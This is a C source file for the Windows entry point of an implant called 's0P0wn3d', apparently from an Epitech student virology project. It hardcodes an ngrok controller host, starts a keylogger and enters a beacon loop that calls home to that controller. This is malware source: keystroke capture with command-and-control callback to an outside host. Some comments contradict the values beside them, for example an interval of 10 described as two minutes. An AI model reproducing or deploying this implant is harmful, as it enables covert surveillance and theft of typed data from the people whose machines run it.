/*
 * s0P0wn3d — Point d'entrée de l'implant (Windows).
 *
 * Usage: s0p0wn3d_implant <controller_host> [controller_port] [interval] [jitter]
 */

#include "beacon.h"
#include "keylogger.h"
#include "../shared/protocol.h"

#include <stdio.h>
#include <stdlib.h>
#include <windows.h>

int main(int argc, char *argv[]) {
    /* Hardcoded ngrok URL - implant will always connect to this controller */
    const char *controller_host = "6bb8-163-5-3-68.ngrok-free.app";
    int controller_port = 80;  /* HTTP */
    int interval = 10;   /* 2 minutes */
    int jitter = 1;       /* ±30 seconds variation */

    (void)argc;  /* Unused - URL is hardcoded */
    (void)argv;

    printf("╔══════════════════════════════════════════╗\n");
    printf("║   s0P0wn3d Implant v%s                ║\n", S0P_VERSION);
    printf("║   Projet Epitech Virology — Pédagogique   ║\n");
    printf("╚══════════════════════════════════════════╝\n\n");

    printf("[*] Controller: %s:%d\n", controller_host, controller_port);
    printf("[*] Beacon interval: %d seconds\n", interval);
    printf("[*] Jitter: ±%d seconds\n\n", jitter);

    keylogger_init();

    int ret = beacon_loop(controller_host, controller_port, interval, jitter);

    keylogger_cleanup();

    /* Keep window open so we can see errors */
    printf("\n[!] Program ended with code %d\n", ret);
    printf("[!] Press Enter to close...\n");
    getchar();

    return ret;
}
